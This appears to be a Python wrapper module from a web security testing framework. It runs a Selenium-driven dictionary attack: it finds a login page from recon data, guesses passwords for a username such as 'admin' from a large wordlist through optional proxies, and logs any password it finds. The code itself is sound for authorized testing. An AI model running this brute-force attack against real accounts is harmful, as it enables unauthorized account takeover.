import sys
import os

sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from modules.base import BaseModule

# Import internal Dictionary Attack logic
from modules.dictionary_attack import PasswordTester

class DictionaryAttackWrapperModule(BaseModule):
    """
    Wrapper for the DictionaryAttack script to make it compatible with DBAS Engine.
    """
    def __init__(self, target: str, config: dict):
        super().__init__(target, config)
        self.username = self.config.get("username", "admin")
        self.password_file = os.path.join(os.path.dirname(__file__), "passwords.txt")
        self.delay = 1.0
        # Was hardcoded to 10 regardless of wordlist size — passwords.txt
        # ships with 9,999 entries, so a fixed 10 silently tested 0.1% of it
        # with no way to configure otherwise. Now configurable; still
        # defaults modestly (this is Selenium-driven, ~10-15s/attempt with
        # jitter/human-simulation delays, so the default keeps a full run
        # reasonably fast — raise dict_attack_max_passwords explicitly for
        # deeper coverage).
        self.max_attempts = int(self.config.get("dict_attack_max_passwords", 25) or 25)
        self.headless = True
        self.session_cookie = self.config.get("session_cookie", "")
        proxies = self.config.get("proxies", [])
        self.proxy = proxies[0] if proxies else ""

        # Estimate a realistic wall-clock budget so a larger max_attempts
        # doesn't get silently truncated by the orchestrator's 300s default
        # (see orchestrator.py _run_module_async and the same fix applied
        # to credential_stuffer_wrapper.py). ~15s/attempt is a conservative
        # per-attempt figure for Selenium + human-simulation jitter delays,
        # plus a one-time browser startup allowance.
        self.estimated_timeout = int(self.max_attempts * 15 * 1.3) + 60

    def run(self):
        # Prefer the real login page discovered during recon (same pattern
        # used by CredentialStufferWrapperModule) over blindly hitting
        # self.target — PasswordTester still auto-detects the actual
        # username/password fields via the DOM once it's on the right page,
        # but it can only do that if it's pointed at a page that has a login
        # form in the first place.
        crawled_list = self.config.get("crawled_pages_list", [])
        target_login_url = self.target
        for item in crawled_list:
            if isinstance(item, dict):
                forms = item.get("forms", [])
                url = item.get("url", "")
                if forms or "login" in url.lower() or "signin" in url.lower():
                    target_login_url = url
                    break

        print(f"    [Dictionary Attack] Target Login URL: {target_login_url}")
        print(f"    [Dictionary Attack] Starting test...")

        tester = PasswordTester(
            target_url=target_login_url,
            username=self.username,
            password_file=self.password_file,
            delay=self.delay,
            max_attempts=self.max_attempts,
            headless=self.headless,
            # dict_attack_verbose lets you turn on per-attempt
            # diagnostics (which URL/keyword decided pass or fail) for
            # debugging against a real target -- off by default since
            # it's noisy across a full wordlist run.
            verbose=bool(self.config.get("dict_attack_verbose", False)),
            session_cookie=self.session_cookie,
            proxy=self.proxy
        )
        
        success = False
        if tester.load_passwords():
            success = tester.run()
            
        success_count = 0
        successful_pw = None
        for pw, status in tester.attempts_log:
            if status == "SUCCESS":
                success_count += 1
                successful_pw = pw
                req_data = {
                    "url": target_login_url,
                    "method": "POST",
                    "headers": {"Content-Type": "application/x-www-form-urlencoded"},
                    "data": {"username": self.username, "password": pw}
                }
                self.log_poc_event("Dictionary_Attack", req_data, f"Valid password found for {self.username}: {pw}")
                    
        self.results = {
            "attempts": len(tester.attempts_log),
            "successful_logins": success_count,
            "found_password": successful_pw,
            "details": tester.attempts_log
        }
        return self.results
